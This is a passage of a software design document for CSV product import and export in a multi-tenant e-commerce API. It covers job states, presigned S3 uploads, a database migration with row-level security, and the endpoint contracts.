# CSV Import / Export — Design

Bulk product CSV import with column mapping and validation, plus filtered CSV export.

Scope: `e-commerce-api/importer/`, `e-commerce-api/exporter/`, `internal/objstore/`,
`migrations/0005_import_export_jobs.sql`, and the 5-step import wizard plus the export
flow in `e-commerce-web/`.

Sources: docs/01 §4.3/§4.4, docs/02 §3.7, docs/03 §6/§10, docs/04 §6, docs/05 §4.3.
Contracts built on: `auth-tenancy-contract.md`, `products-contract.md`,
`categories-contract.md`, `media-contract.md`, `frontend-foundation-contract.md`.

**Design only.** SQL, JSON and type signatures below are contracts, not implementations.

---

## 0. What this feature assumes and what it adds

**Assumed to exist — do not rebuild (foundation, wave 1–2):**

| Thing | Used for |
|---|---|
| `db.WithTenantTx` / `db.WithTenantTxAs` | every SQL statement; RLS scopes it |
| `auth.ContextWithOrg` / `auth.RunAsTenant` / `auth.TenantRef` | worker tenant context. Media proved this path and reported it serves us unchanged. We use it verbatim. |
| `web.Decode` / `JSON` / `Page` / `ErrorFrom` / `APIError` constructors | HTTP surface |
| middleware `Authenticate → RateLimitUser → CSRF → Tenant → (ReadOnlyGuard) → RequireRole` | route mounting |
| `plan.CheckLimit`, `plan.CheckLimitN`, `plan.Current`, `plan.Usage` | quota, up front and per batch |
| `activity.Record` (`EntityImport`, `EntityExport`, `ActionImported`, `ActionExported` already exist in the 0001 enums) | audit |
| `web.NewLimiter` / `Limiter.Allow` | per-org rate limits |
| asynq client + `ServeMux` in `cmd/worker/main.go`, the shared `RetryDelayFunc` and `ErrorHandler` | task registration |
| media's asynq conventions (§6.1 of `media-design.md`) | task naming, payload shape, retries, timeouts, enqueue-after-commit |

**What this feature adds to shared space:**

1. `internal/objstore` — a thin S3 wrapper shared by `importer` and `exporter` (§3.1).
2. Four exported symbols in `product/` — the seam (§4).
3. `migrations/0005_import_export_jobs.sql` and three entries appended to
   `testutil.TenantTables`.

Nothing else outside `importer/` and `exporter/` changes, apart from one route-mount line in
`cmd/api/main.go` and one `RegisterTasks` line per feature in `cmd/worker/main.go`.

---

## 1. Pipeline at a glance

```
 browser                    API (chi)                 S3                     worker (asynq)
    │                          │                       │                          │
    │ 1 POST /imports/uploads  │  one exact key,        │                          │
    │─────────────────────────►│  10-min, single-use    │                          │
    │◄─────────────────────────│  policy pins 25 MB     │                          │
    │  {upload_url, fields,    │                        │                          │
    │   storage_key}           │                        │                          │
    │ 2 POST multipart ─────────────────────────────────►│ orgs/{org}/imports/{tok}.csv
    │◄──────────────────────────────────────── 204 ─────│                          │
    │                          │                        │                          │
    │ 3 POST /imports/preview  │ stream, sniff, count,   │                          │
    │─────────────────────────►│ validate first 100 ────►│  (one ranged + one full  │
    │◄─────────────────────────│                        │   sequential read)        │
    │  {headers, rows[100],    │                        │                          │
    │   total_rows, new_rows,  │                        │                          │
    │   plan_projection}       │                        │                          │
    │                          │                        │                          │
    │ 4 POST /imports          │ re-count, plan check,   │                          │
    │─────────────────────────►│ concurrency slot,       │                          │
    │◄──── 202 {id, queued} ───│ INSERT job, COMMIT,     │                          │
    │                          │ then enqueue ───────────┼─────────────────────────►│
    │                          │                        │  5 stream CSV, validate,  │
    │ 6 GET /imports/{id} ×N   │                        │    upsert 500/txn,        │
    │─────────────────────────►│◄── import_jobs row ────┼─   error rows to table    │
    │  {status, progress, …}   │                        │  7 materialise errors.csv │
    │                          │                        │◄─────────────────────────│
    │ 8 GET /imports/{id}/error-report → 15-min signed GET URL                      │
```

Export is the same skeleton with three fewer steps: `POST /exports` → `export:generate` →
stream products out of Postgres into a multipart S3 upload → `GET /exports/{id}` returns a
1-hour signed URL.

Two layers per feature folder, per TDD §4: `handler.go` never writes SQL, `store.go` never
touches `http.ResponseWriter`. Worker task handlers live in `task.go` inside the same folder.

---

## 2. Job state machine

```
                        ┌──────────────────────── (5) ─────────────────────┐
                        │                                                   ▼
  (1)         (2)       │        (3)                                    ┌────────┐
 ─────► queued ─────► processing ──────► completed                      │ failed │
          │              │      └──────► completed_with_errors          └────────┘
          │              │                                                   ▲
          └──── (4) ─────┴─────────────────────────────────────────────── (4,5)
```

| # | Transition | Guard (the `UPDATE … WHERE` clause is the guard) |
|---|---|---|
| 1 | *(create)* → `queued` | inserted inside the create transaction, after the plan and concurrency checks |
| 2 | `queued` → `processing` | `UPDATE import_jobs SET status='processing', started_at=now(), heartbeat_at=now() WHERE id=$1 AND status='queued' RETURNING *`. **Zero rows ⇒ the task returns `asynq.SkipRetry` and does nothing.** This is what makes asynq's at-least-once delivery safe. |
| 3 | `processing` → `completed` / `completed_with_errors` | `WHERE id=$1 AND status='processing'`; `completed_with_errors` iff `error_rows > 0` |
| 4 | any non-terminal → `failed` | set `error_code`, `error_message`; raised by the worker on an unrecoverable error, or by the reaper |
| 5 | `processing` → `failed` (retry exhausted / worker lost) | asynq `ErrorHandler` on final attempt, or the `csv:reap` sweeper when `heartbeat_at < now() - 5 min` |

**Terminal states are absorbing.** There is no transition out of `completed`,
`completed_with_errors` or `failed`. `POST /imports/{id}/retry` does not reopen a job — it
creates a **new** job row that reuses the same `source_file_key`, `column_mapping` and
`options`. That keeps the audit trail honest and makes the retry path identical to the create
path (same plan check, same concurrency check).

**Crash safety (IMP-T08).** Three independent mechanisms, in order of who wins:

1. **asynq retry.** `MaxRetry: 3`. The retried handler finds `status='processing'` *with its own
   job id*, reads `resume_after_row`, and fast-forwards the scanner (parse-and-discard) to that
   row before doing any work. Because `resume_after_row` is written **inside the same
   transaction as the batch it describes**, a crash can never leave the pointer ahead of the
   data.
2. **The reaper.** `csv:reap`, an `asynq.Scheduler` periodic task every 2 minutes, moves
   `processing` jobs whose `heartbeat_at` is older than 5 minutes to `failed`
   (`error_code: "worker_lost"`), and re-enqueues `queued` jobs older than 15 minutes. This
   covers the case where the enqueue itself was lost (API committed, Redis was down).
3. **The row is the outbox.** Media needed a separate `media_deletions` table because the
   deletion intent had nowhere else to live. Here the `import_jobs` row *is* the durable
   intent, so no outbox table is needed: an enqueue that fails leaves a `queued` row that the
   reaper finds. Enqueue still happens **after** commit, never inside the transaction.

Whichever mechanism fires, the terminal state is always reached and always carries a message the
UI can render. A job never sits ambiguous.

---

## 3. Object storage

### 3.1 CSV needs its own presign path — the justification

Media's presign is deliberately image-specific. Reusing it would mean parameterising almost
every decision it makes:

| Media's decision | CSV needs |
|---|---|
| 5 MiB `content-length-range` | **25 MiB** |
| `Content-Type` ∈ {jpeg,png,webp}, `eq` in the policy | `text/csv`, plus `application/vnd.ms-excel` and `application/octet-stream` (what browsers actually send for `.csv`) |
| magic-byte sniff on 512 B, must match the declared type | **CSV has no magic bytes.** The sniff inverts: we assert what it *is not* (gzip, zip, PDF, ELF, PE) and that it decodes as text |
| `pending/` → sniff → `CopyObject` promote → CDN prefix | **no promotion, ever.** A CSV is never CDN-served and never public. It stays in `orgs/{org}/imports/` and is read only by the API and the worker, server-side. |
| 5-minute grant (5 MB on a slow line) | **10 minutes** (25 MB on a slow line) |
| 1-day lifecycle on `pending/` | 7-day lifecycle on `imports/`, so a failed job can be retried without re-uploading |
| decompression-bomb guard on pixel dimensions | field/record size caps and a row cap |

Six of the seven security-relevant knobs differ, and the promotion step — the core of media's
design — does not apply at all. Generalising `media/storage.go` would produce a function whose
body is `if isImage { … } else { … }`: an abstraction that is all parameters and no shared
logic, and one where an edit for images can silently loosen CSV.

**Decision.** Extract only the genuinely generic mechanics into `internal/objstore`:

```go
package objstore   // concrete struct over AWS SDK v2. No interface — MinIO is the second impl.

func (s *Store) PresignPost(ctx, PostSpec) (PostGrant, error) // exact key, size range, TTL, extra conditions
func (s *Store) Head(ctx, key string) (ObjectInfo, error)
func (s *Store) GetRange(ctx, key string, from, to int64) ([]byte, error)
func (s *Store) GetStream(ctx, key string) (io.ReadCloser, error)   // <- the import read path
func (s *Store) NewMultipartWriter(ctx, key, contentType string) (io.WriteCloser, error) // <- the write path
func (s *Store) SignedGetURL(ctx, key string, ttl time.Duration, downloadAs string) (string, error)
func (s *Store) Delete(ctx, keys ...string) error
```

`importer/keys.go` and `exporter/keys.go` own their own key generation, prefix validation and
policy conditions. `media/storage.go` is **not** touched — refactoring a green, shipped feature
to share a helper it does not need is churn. The foundation rule "shared code only in `web/` and
`db/`" is met in spirit by the existing precedent of `internal/config` and `internal/testutil`;
`objstore` earns promotion because it has two consumers *at birth* (importer and exporter), which
is exactly the trigger the frontend contract states for promoting shared code. Flagged in §14.

### 3.2 Key layout

```
orgs/{org_id}/imports/{token}.csv                 ← client writes here (presigned POST)
orgs/{org_id}/imports/{job_id}/errors.csv         ← worker-written error report
orgs/{org_id}/exports/{job_id}/{basename}.csv     ← worker-written export
```

- `token` — 22 chars of base64url over 16 `crypto/rand` bytes (128 bits). Same rule as media.
- **The user's filename never enters a key.** It is stored in `import_jobs.source_filename`
  for display and used as the `Content-Disposition` filename on the export download only, after
  being reduced to `[A-Za-z0-9._-]{1,80}`.
- `basename` for exports is `products-{YYYYMMDD-HHMMSS}` — server-generated, never client input.

### 3.3 Bucket configuration (delta from media §5.2)

| Setting | Value |
|---|---|
| CORS | add `AllowedMethods: [POST]` for the `imports/` prefix; unchanged otherwise |
| CDN | **the `imports/` and `exports/` prefixes are excluded from the CDN origin path.** They are reachable only through signed GET URLs minted by the API. |
| Lifecycle | expire `orgs/*/imports/*` after 7 days; expire `orgs/*/exports/*` after 7 days |
| Encryption | SSE-S3 (AES256), pinned in the presign policy as media does |

IAM: the API role gets `s3:GetObject` on `orgs/*/imports/*` (it streams the file to count rows).
The worker role gets `GetObject` on `orgs/*/imports/*` and `PutObject` on `orgs/*/imports/*` and
`orgs/*/exports/*`. Neither role gets `DeleteObject` on `exports/*` — the lifecycle rule is the
only deletion path, so no handler bug can destroy a customer's export.

---

## 4. The seam with the products feature

`importer` and `exporter` must not re-derive product semantics. Two things in particular are
*dangerous* to duplicate: description sanitization (a divergence is an XSS hole) and list-filter
parsing (a divergence silently changes what EXP-T01 exports). Both live in `product/` and are
authoritative there.

**Decision: a narrow, one-directional, explicitly-named seam.** `product/` grows one new file,
`product/seam.go`, exporting exactly this and nothing more:

```go
package product

// --- shared with importer -------------------------------------------------
func SanitizeDescription(raw string) (null.String, error)   // products-contract §6, byte-identical
func ValidateName(raw string) (string, error)               // 1..200, trimmed
func ValidateSKU(raw string) (string, error)                // 1..64, ^[A-Za-z0-9._-]+$
func ParseMoney(raw string) (decimal, error)                // the ^(0|[1-9]\d{0,9})(\.\d{1,2})?$ rule
func NormalizeTags(raw []string) ([]string, error)          // trim, dedupe, <=20, <=50 chars each
func ParseStatus(raw string) (Status, error)

// --- shared with exporter -------------------------------------------------
type ListFilters struct { Q, CategoryID, Status, PriceMin, PriceMax string; Tags []string; Sort string }
func ParseListFilters(v url.Values) (ListFilters, error)    // the SAME parser GET /v1/products uses
func (f ListFilters) Normalized() map[string]any            // canonical form, stored in export_jobs.filters

// Keyset-paged read of the same filtered query. Calls fn once per row, in order,
// and never materialises more than `pageSize` rows.
func StreamExport(ctx context.Context, tx pgx.Tx, f ListFilters, after Cursor, pageSize int,
                  fn func(ExportRow) error) (next Cursor, more bool, err error)
```

`importer` and `exporter` import `product`. `product` imports neither. The dependency direction
is asserted by a `go list`-based test alongside the existing dependency-direction check.

**Why not the alternative.** Putting these helpers in `web/` would make `web` depend on product
semantics and invert the foundation's stated dependency direction. Copying them into `importer/`
would mean two sanitizers, and the first time the products allowlist is tightened for a CVE, the
import path would keep the hole. The seam is the smaller evil, and it is *named* so a reviewer
can see the whole coupling in one screen. Flagged in §14.

`importer` does **not** call `product.Store.Create` per row: 50 000 single-row transactions would
blow the 10-minute budget by an order of magnitude. It owns its own batch-upsert SQL (§7.3),
which is bulk-specific and has no single-row equivalent to reuse.

---

## 5. Migration `0005_import_export_jobs.sql`

Migrations 0001–0004 exist and are not touched. This file runs as `app_owner`.

```sql
-- 0005_import_export_jobs.sql
-- Depends on: 0001 (organizations, users, app_current_org(), set_updated_at()),
--             0003 (products) for the FK-free but semantically-tied error rows.

CREATE TYPE job_status AS ENUM ('queued', 'processing', 'completed',
                                'completed_with_errors', 'failed');

-- ---------------------------------------------------------------- import_jobs
CREATE TABLE import_jobs (
  id                uuid PRIMARY KEY DEFAULT gen_random_uuid(),
  organization_id   uuid NOT NULL REFERENCES organizations(id) ON DELETE CASCADE,
  created_by        uuid NOT NULL REFERENCES users(id),

  source_file_key   text NOT NULL,
  source_filename   text,                            -- display only, never a key component
  source_bytes      bigint,
  column_mapping    jsonb NOT NULL,                  -- {"CSV Header": "product_field", ...}
  options           jsonb NOT NULL DEFAULT '{}',     -- {update_existing_by_sku, create_missing_categories}

  status            job_status NOT NULL DEFAULT 'queued',
  total_rows        integer,                         -- data rows, excludes the header
  new_row_count     integer,                         -- rows whose SKU is not yet in the org
  processed_rows    integer NOT NULL DEFAULT 0,
  success_rows      integer NOT NULL DEFAULT 0,
  created_rows      integer NOT NULL DEFAULT 0,
  updated_rows      integer NOT NULL DEFAULT 0,
  error_rows        integer NOT NULL DEFAULT 0,      -- source rows with >=1 error
  error_count       integer NOT NULL DEFAULT 0,      -- individual (row,field) errors

  resume_after_row  integer NOT NULL DEFAULT 0,      -- last row committed; retry fast-forwards past it
  error_report_key  text,
  error_code        text,                            -- machine code when status='failed'
  error_message     text,                            -- one sentence, safe to render

  retry_of          uuid REFERENCES import_jobs(id) ON DELETE SET NULL,
  heartbeat_at      timestamptz,
  started_at        timestamptz,
  finished_at       timestamptz,
  created_at        timestamptz NOT NULL DEFAULT now(),
  updated_at        timestamptz NOT NULL DEFAULT now(),

  CONSTRAINT import_jobs_counts_sane CHECK (
    processed_rows >= 0 AND success_rows >= 0 AND error_rows >= 0
    AND created_rows + updated_rows = success_rows),
  CONSTRAINT import_jobs_terminal_finished CHECK (
    (status IN ('completed','completed_with_errors','failed')) = (finished_at IS NOT NULL))
);

CREATE INDEX idx_import_jobs_org         ON import_jobs (organization_id);
CREATE INDEX idx_import_jobs_org_created ON import_jobs (organization_id, created_at DESC);
CREATE INDEX idx_import_jobs_active      ON import_jobs (organization_id, created_at DESC)
  WHERE status IN ('queued','processing');
CREATE INDEX idx_import_jobs_reap        ON import_jobs (heartbeat_at)
  WHERE status = 'processing';

-- Target of the composite FK below (foundation §8 cross-tenant join defence).
ALTER TABLE import_jobs ADD CONSTRAINT import_jobs_org_id_key UNIQUE (organization_id, id);

-- ------------------------------------------------------------ import_job_errors
-- One row per (source row, offending field). Durable so a worker restart does not
-- lose already-found errors, and so GET /imports/{id} can show a preview without S3.
CREATE TABLE import_job_errors (
  id              bigserial PRIMARY KEY,
  organization_id uuid NOT NULL REFERENCES organizations(id) ON DELETE CASCADE,
  import_job_id   uuid NOT NULL REFERENCES import_jobs(id) ON DELETE CASCADE,
  row_number      integer NOT NULL,      -- 1-based SOURCE LINE: header is 1, first data row is 2
  column_name     text,                  -- the CSV header, NULL for whole-row problems
  field           text,                  -- the mapped product field, NULL when unmapped
  value           text,                  -- truncated to 200 chars
  issue           text NOT NULL,         -- machine code, §8.4
  message         text NOT NULL,         -- one human sentence
  sku             text,
  created_at      timestamptz NOT NULL DEFAULT now(),

  FOREIGN KEY (organization_id, import_job_id)
      REFERENCES import_jobs (organization_id, id) ON DELETE CASCADE
);

CREATE INDEX idx_import_job_errors_job ON import_job_errors (import_job_id, row_number, id);
CREATE INDEX idx_import_job_errors_org ON import_job_errors (organization_id);

-- ---------------------------------------------------------------- export_jobs
CREATE TABLE export_jobs (
  id              uuid PRIMARY KEY DEFAULT gen_random_uuid(),
  organization_id uuid NOT NULL REFERENCES organizations(id) ON DELETE CASCADE,
  created_by      uuid NOT NULL REFERENCES users(id),
  filters         jsonb NOT NULL DEFAULT '{}',       -- product.ListFilters.Normalized()
  status          job_status NOT NULL DEFAULT 'queued',
  file_key        text,
  file_bytes      bigint,
  row_count       integer,
  error_code      text,
  error_message   text,
  heartbeat_at    timestamptz,
  started_at      timestamptz,
  finished_at     timestamptz,
  created_at      timestamptz NOT NULL DEFAULT now(),
  updated_at      timestamptz NOT NULL DEFAULT now(),

  CONSTRAINT export_jobs_terminal_finished CHECK (
    (status IN ('completed','completed_with_errors','failed')) = (finished_at IS NOT NULL))
);

CREATE INDEX idx_export_jobs_org         ON export_jobs (organization_id);
CREATE INDEX idx_export_jobs_org_created ON export_jobs (organization_id, created_at DESC);
CREATE INDEX idx_export_jobs_active      ON export_jobs (organization_id, created_at DESC)
  WHERE status IN ('queued','processing');
CREATE INDEX idx_export_jobs_reap        ON export_jobs (heartbeat_at)
  WHERE status = 'processing';

-- ------------------------------------------------------- RLS (template verbatim)
-- Repeated for import_jobs, import_job_errors, export_jobs.
ALTER TABLE import_jobs ENABLE ROW LEVEL SECURITY;
ALTER TABLE import_jobs FORCE  ROW LEVEL SECURITY;
CREATE POLICY tenant_isolation ON import_jobs
  FOR ALL TO app_rw
  USING      (organization_id = (SELECT app_current_org()))
  WITH CHECK (organization_id = (SELECT app_current_org()));
GRANT SELECT, INSERT, UPDATE, DELETE ON import_jobs TO app_rw;
CREATE TRIGGER import_jobs_set_updated_at BEFORE UPDATE ON import_jobs
  FOR EACH ROW EXECUTE FUNCTION set_updated_at();
-- import_job_errors additionally: GRANT USAGE, SELECT ON SEQUENCE import_job_errors_id_seq TO app_rw;
```

Notes on the shape:

- **`import_job_errors` is RLS-protected like everything else.** Media's `media_deletions` opted
  out because its worker has no tenant; ours always does (`auth.RunAsTenant`), so there is no
  reason to create a fourth non-RLS table.
- The composite FK `(organization_id, import_job_id) → import_jobs (organization_id, id)` is the
  cross-tenant join defence the foundation mandates for any table linking tenant-owned rows —
  same rule that forced `product_categories.organization_id`.
- `resume_after_row` and the counters are updated **inside the batch transaction**, so progress,
  the resume pointer and the data are one atomic unit. There is no code path where they disagree.
- No `plan.RegisterCount` call from this feature. Products already registered the
  archived-rows-excluded count; overriding it here would silently change quota semantics.
- `testutil.TenantTables` gains `import_jobs`, `import_job_errors`, `export_jobs`, and the
  feature fixture seeds at least one row in each so the ISO-T06 probe is not vacuous.

---

## 6. API surface

Base `/v1`. All routes authenticated. `details` is an **array** `[{field, issue}]` for
`VALIDATION_ERROR`; an **object** for the business codes. `VALIDATION_ERROR` is **400**.
Cross-tenant ids are **404**, never 403. `limit` outside {25,50,100} is rejected, not clamped.

| Method | Path | admin | manager | viewer | ReadOnlyGuard | Success |
|---|---|:--:|:--:|:--:|:--:|---|
| POST | `/imports/uploads` | ✅ | ✅ | 403 | yes | 201 grant |
| POST | `/imports/preview` | ✅ | ✅ | 403 | yes | 200 preview |
| POST | `/imports` | ✅ | ✅ | 403 | yes | **202** job |
| GET | `/imports` | ✅ | ✅ | 403 | no | 200 `{data, meta}` |
| GET | `/imports/{id}` | ✅ | ✅ | 403 | no | 200 job |
| GET | `/imports/{id}/error-report` | ✅ | ✅ | 403 | no | 200 `{download_url, expires_at}` |
| POST | `/imports/{id}/retry` | ✅ | ✅ | 403 | yes | **202** new job |
| POST | `/exports` | ✅ | ✅ | ✅ | **no** | **202** job |
| GET | `/exports` | ✅ | ✅ | ✅ | no | 200 `{data, meta}` |
| GET | `/exports/{id}` | ✅ | ✅ | ✅ | no | 200 job |

**RBAC, restated because it is the one asymmetry in the product:** import is manager+, export is
viewer+ (docs/05 §4.3, foundation RBAC matrix). A viewer calling any `/imports*` route gets 403,
including the reads — a viewer has no business seeing another user's import history.

**`POST /exports` deliberately carries no `ReadOnlyGuard`.** An organization past its payment
grace window is blocked from *creating catalog data*; blocking it from getting its own data out
would be a data-portability failure (and a GDPR one). Export writes no product row. Flagged in §14.

### 6.1 `POST /v1/imports/uploads` → 201

```jsonc
// Request
{ "filename": "products-aug.csv", "content_type": "text/csv", "size_bytes": 4823001 }
```

| Field | Required | Rules |
|---|---|---|
| `filename` | yes | 1..255. Display only; never enters the key |
| `content_type` | yes | one of `text/csv`, `application/csv`, `application/vnd.ms-excel`, `application/octet-stream`. Case-sensitive, no parameters |
| `size_bytes` | yes | integer > 0 and ≤ `26214400` (25 MiB) |

```jsonc
// 201
{
  "upload_url": "https://bucket.s3.eu-west-1.amazonaws.com",
  "fields": { "key": "orgs/0f9c…/imports/Xq7f…csv", "Content-Type": "text/csv",
              "acl": "private", "x-amz-server-side-encryption": "AES256",
              "policy": "eyJ…", "x-amz-algorithm": "…", "x-amz-credential": "…",
              "x-amz-date": "…", "x-amz-signature": "…" },
  "storage_key": "orgs/0f9c…/imports/Xq7f….csv",
  "expires_at": "2026-08-12T10:10:00Z",
  "max_bytes": 26214400,
  "max_rows": 50000
}
```

`fields` is opaque — append **all** of it first, the file **last**, `withCredentials = false`,
no `Authorization` header. Exactly media's step 2; the frontend reuses that code path unchanged.

| Status | `code` | When |
|---|---|---|
| 400 | `VALIDATION_ERROR` | missing/blank field, `size_bytes ≤ 0`, unknown field |
| 400 | `FILE_TOO_LARGE` | `size_bytes > 26214400`; `details {size_bytes, max_bytes}` |
| 400 | `UNSUPPORTED_MEDIA_TYPE` | `content_type` outside the set; `details {declared, accepted}` |
| 403 | `FORBIDDEN` | viewer, or `org_read_only` |
| 429 | `RATE_LIMITED` | more than 10 import presigns/min/org |

The signed policy pins `content-length-range [1, 26214400]`, so **25 MB is enforced at the S3
edge** regardless of what the client declared (IMP-T06). `size_bytes` is advisory UX only.

### 6.2 `POST /v1/imports/preview` → 200

The wizard's Validate step (docs/04 §6 step 3). Synchronous, 10/min/org.

```jsonc
// Request
{ "file_key": "orgs/0f9c…/imports/Xq7f….csv",
  "column_mapping": { "Product Name": "name", "SKU": "sku", "Price": "price",
                      "Category": "category_path", "Tags": "tags", "Status": "status" },
  "options": { "update_existing_by_sku": true, "create_missing_categories": false } }
```

```jsonc
// 200
{
  "headers": ["Product Name", "SKU", "Price", "Category", "Tags", "Status", "Notes"],
  "suggested_mapping": { "Product Name": "name", "SKU": "sku", "Price": "price",
                         "Category": "category_path", "Tags": "tags",
                         "Status": "status", "Notes": null },
  "delimiter": ",",
  "total_rows": 5000,
  "new_row_count": 4300,
  "existing_row_count": 700,
  "sample": [
    { "row_number": 2, "status": "ok",
      "values": { "name": "Blue Cotton T-Shirt", "sku": "TSHIRT-BLU-M", "price": "19.99" },
      "errors": [] },
    { "row_number": 3, "status": "error",
      "values": { "name": "", "sku": "TSHIRT-BLU-L", "price": "-2" },
      "errors": [ { "column": "Product Name", "field": "name",  "issue": "required",
                    "message": "Name is required." },
                  { "column": "Price",        "field": "price", "issue": "invalid_number",
                    "message": "Price must be a number with at most 2 decimals." } ] }
  ],
  "sample_error_rows": 12,
  "plan": { "resource": "products", "used": 342, "limit": 1000, "plan": "starter",
            "after_import": 4642, "would_exceed": true }
}
```

- `sample` covers the **first 100 data rows** and is the dry run docs/04 §6 asks for.
- `total_rows`, `new_row_count` and `existing_row_count` are computed over the **whole file**, not
  the sample — the Confirm step must show the truth, and `plan.after_import` depends on it.
- Preview never writes a `products` row and never creates a category, even when
  `create_missing_categories` is true; a would-be-created category is reported as
  `issue: "category_would_be_created"`, `status: "warning"`.
- The scanner used here is byte-identical to the worker's (`importer/scanner.go`), so a row that
  previews clean cannot fail differently later for a parsing reason.

Errors: 400 `VALIDATION_ERROR` · 400 `UPLOAD_NOT_FOUND` · 400 `TOO_MANY_ROWS` ·
400 `UNSUPPORTED_MEDIA_TYPE` · 400 `FILE_TOO_LARGE` · 422 `INVALID_MAPPING` · 403 · 429.

### 6.3 `POST /v1/imports` → 202

Request body is identical to preview's. Response:

```jsonc
// 202
{ "id": "…uuid…", "status": "queued", "total_rows": 5000, "new_row_count": 4300,
  "created_at": "2026-08-12T09:00:00Z" }
```

What the handler does, in order, before answering:

1. `objstore.Head(file_key)` — exists? `ContentLength ≤ 25 MiB`? Prefix is
   `orgs/{request_org_id}/imports/`? → else 400.
2. Consume the Redis upload intent (`GETDEL`) — single use, so the same key cannot seed ten jobs.
   *(Retry re-uses the key without an intent; see §6.6.)*
3. Content sniff on the first 512 B — reject gzip/zip/PDF/ELF/PE/UTF-16-BOM (§10.2).
4. **Stream the whole object once** through `importer/scanner.go`, counting RFC-4180 *records*
   (quote-aware, so an embedded newline does not inflate the count) and collecting the lowercased
   SKU set. Abort at record 50 001 → **400 `TOO_MANY_ROWS`** (IMP-T06). O(1) memory.
5. Open the tenant transaction:
   a. Probe existing SKUs in chunks of 5 000 (`WHERE sku = ANY($1::citext[])`) → `new_row_count`.
   b. `plan.CheckLimitN(ctx, tx, plan.ResourceProducts, new_row_count)` → **402** with the
      standard `{resource, used, limit, plan}` details (IMP-T07, up-front half).
   c. Concurrency guard (§9) → **429 `JOB_LIMIT_REACHED`** on the 6th active job (IMP-T09).
   d. `INSERT INTO import_jobs (…) VALUES (…, 'queued')`.
   e. `activity.Record(EntityImport, jobID, ActionImported, {rows, filename})`.
6. Commit, **then** `asynq.Enqueue`. A failed enqueue leaves a `queued` row for the reaper.

**Latency budget.** Step 4 is the only expensive part: one sequential S3 read of ≤ 25 MB with a
64 KiB buffer, ~0.4–1.5 s. Step 5a is ≤ 10 index probes on `(organization_id, sku)`. Total worst
case ≈ 2 s, inside the 15 s `statement_timeout` (and step 4 is outside the transaction entirely).
This cost buys the exact up-front quota number that IMP-T07 requires and removes any dependence
on a client-supplied row count.

Errors: 400 `VALIDATION_ERROR` / `UPLOAD_NOT_FOUND` / `FILE_TOO_LARGE` / `TOO_MANY_ROWS` /
`UNSUPPORTED_MEDIA_TYPE` · 402 `PLAN_LIMIT_REACHED` · 403 · 422 `INVALID_MAPPING` ·
429 `JOB_LIMIT_REACHED` / `RATE_LIMITED`.

#### The `column_mapping` contract

An object keyed by **CSV header text**, valued by a target field or `null`.

| Target field | Type in the cell | Notes |
|---|---|---|
| `name` | text | **required to be mapped** |
| `sku` | text | **required to be mapped** |
| `description` | HTML/text | sanitized by `product.SanitizeDescription`; ≤ 100 KiB |
| `price` | decimal string | default `"0"` when the cell is empty |
| `compare_at_price` | decimal string | empty ⇒ `null` |
| `cost` | decimal string | empty ⇒ `null` |
| `status` | `draft`\|`active`\|`archived` | empty ⇒ `draft` |
| `tags` | comma-separated | ≤ 20, each ≤ 50 chars |
| `category_path` | `A > B > C`, multiple paths separated by `\|` | §7.5 |
| `null` / absent | — | the column is **ignored** |

`422 INVALID_MAPPING` with `details {missing: ["name"], unknown_headers: [...], duplicate_targets: ["sku"]}`
when: `name` or `sku` is unmapped; a header is not present in the file; the same target is mapped
twice; or a target is outside the table. This is a semantic rejection of a well-formed request,
hence 422 — the same reasoning products uses for `INVALID_CATEGORY` and media for
`INVALID_IMAGE_SET`.

### 6.4 `GET /v1/imports/{id}` → 200

```jsonc
{
  "id": "…", "status": "processing",
  "source_filename": "products-aug.csv",
  "options": { "update_existing_by_sku": true, "create_missing_categories": false },
  "total_rows": 5000, "processed_rows": 3200,
  "success_rows": 3150, "created_rows": 2900, "updated_rows": 250,
  "error_rows": 50, "error_count": 61,
  "progress": 0.64,
  "error_report_url": null,
  "error_preview": [
    { "row_number": 17, "column": "Price", "field": "price", "value": "-2",
      "issue": "invalid_number", "message": "Price must be a number with at most 2 decimals.",
      "sku": "TSHIRT-BLU-L" }
  ],
  "error_code": null, "error_message": null,
  "created_by": { "id": "…", "full_name": "Jane Doe" },
  "created_at": "…", "started_at": "…", "finished_at": null
}
```

- `progress` = `processed_rows / total_rows`, rounded to 4 dp, `0` when `total_rows` is null,
  and **exactly `1` only in a terminal state** — a bar must never sit at 100% while still running.
- `error_preview` is the first **10** errors, always present (`[]` when none), so the Result step
  can show something without a download.
- `error_report_url` is `null` until the report is materialised; use the dedicated endpoint (§6.5)
  rather than caching this value — it is a short-lived signed URL and is re-minted per request.
- Terminal `failed` populates `error_code` ∈ {`worker_lost`, `source_unreadable`,
  `too_many_errors`, `storage_unavailable`, `internal`} and a renderable `error_message`.

`GET /v1/imports` is the same object, paginated (`page`/`limit` ∈ {25,50,100}, newest first),
with `?status=` accepting a comma list of `job_status` values. The list view's persistent banner
polls `GET /imports?status=queued,processing&limit=25`.

### 6.5 `GET /v1/imports/{id}/error-report` → 200

```jsonc
{ "download_url": "https://s3…X-Amz-Expires=900…",
  "expires_at": "2026-08-12T09:15:00Z",
  "filename": "products-aug-errors.csv",
  "error_rows": 50, "error_count": 61 }
```

404 when the job is not visible **or** has no report. **15-minute** TTL — shorter than the export
URL because the error report is generated in direct response to a user action and is re-mintable
on demand, so a long-lived bearer URL buys nothing.

### 6.6 `POST /v1/imports/{id}/retry` → 202

No body. Creates a **new** job reusing `source_file_key`, `column_mapping`, `options`, with
`retry_of = {id}`. Runs the full create path: size check, row count, plan check (402 possible),
concurrency check (429 possible).

- `409 CONFLICT {issue: "not_retryable", status: "completed"}` when the source job is not `failed`
  or `completed_with_errors`.
- `400 UPLOAD_NOT_FOUND` when the source object has aged out of the 7-day lifecycle — the UI then
  sends the user back to step 1. No intent is consumed here; the org-prefix check plus the
  `import_jobs` row proving we issued that key is the authorization.

### 6.7 `POST /v1/exports` → 202 and `GET /v1/exports/{id}` → 200

```jsonc
// POST request — the SAME filter vocabulary as GET /v1/products (products-contract §3)
{ "filters": { "q": "tee", "status": "active", "category_id": "…", "tags": "summer,sale",
               "price_min": "10", "price_max": "50", "sort": "-updated_at" } }
// 202
{ "id": "…", "status": "queued", "created_at": "…" }
```

Filters are parsed by `product.ParseListFilters` — the identical parser, so an invalid `sort` or
an out-of-pattern `price_min` produces the identical 400 the list endpoint produces. `page` and
`limit` are **rejected** (`unknown_field`): an export is the whole filtered set by definition.

```jsonc
// GET, completed
{ "id": "…", "status": "completed", "row_count": 342, "file_bytes": 61044,
  "filters": { … normalized … },
  "download_url": "https://s3…X-Amz-Expires=3600…",
  "expires_at": "2026-08-12T11:00:00Z",
  "filename": "products-20260812-100000.csv",
  "created_at": "…", "finished_at": "…" }
```
